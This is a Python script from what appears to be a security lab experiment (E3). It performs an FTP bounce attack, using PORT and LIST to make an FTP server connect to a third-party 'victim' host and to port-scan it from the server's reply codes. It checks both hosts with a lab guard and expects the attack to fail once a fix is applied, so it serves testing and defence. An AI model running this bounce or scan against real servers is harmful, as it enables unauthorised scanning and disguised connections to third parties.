"""E3: FTP bounce (spec section 6, experiment E3).

A logged-in attacker uses PORT to make the server open a connection
to a third party (the `victim` container) on the attacker's behalf,
instead of to the attacker's own address. The victim sees the
connection coming from the FTP server, not from the attacker -- and
the server's response code (150/226 vs 425) leaks whether the target
port was open, which is enough to port-scan the victim through the
server.

Usage:
    python attacks/e3_bounce/bounce.py \\
        --host 172.28.0.10 --port 2121 \\
        --user alice --password lab-secret-1 \\
        --victim-host 172.28.0.30 --victim-port 9999
"""
import argparse
import asyncio
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", ".."))
from attacks.lab_guard import assert_in_lab  # noqa: E402


async def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=2121)
    ap.add_argument("--user", required=True)
    ap.add_argument("--password", required=True)
    ap.add_argument("--victim-host", required=True)
    ap.add_argument("--victim-port", type=int, required=True)
    args = ap.parse_args()

    assert_in_lab(args.host)
    assert_in_lab(args.victim_host)

    reader, writer = await asyncio.open_connection(args.host, args.port)
    print((await reader.readline()).decode().strip())

    writer.write(f"USER {args.user}\r\n".encode())
    await writer.drain()
    print((await reader.readline()).decode().strip())

    writer.write(f"PASS {args.password}\r\n".encode())
    await writer.drain()
    print((await reader.readline()).decode().strip())

    h1, h2, h3, h4 = args.victim_host.split(".")
    p1, p2 = args.victim_port // 256, args.victim_port % 256
    writer.write(f"PORT {h1},{h2},{h3},{h4},{p1},{p2}\r\n".encode())
    await writer.drain()
    print("PORT ->", (await reader.readline()).decode().strip())

    writer.write(b"LIST\r\n")
    await writer.drain()
    reply = (await reader.readline()).decode().strip()
    print("LIST ->", reply)

    if reply.startswith("150") or reply.startswith("125"):
        print(">>> Server connected to the victim on our behalf: BOUNCE SUCCEEDED")
        print(">>> Check the victim container's log for the connecting source IP")
        extra = await reader.readline()
        print(extra.decode(errors="replace").strip())
    else:
        print(">>> Server refused the PORT/transfer (expected once I1 is applied in v2)")

    writer.write(b"QUIT\r\n")
    await writer.drain()
    writer.close()


if __name__ == "__main__":
    asyncio.run(main())
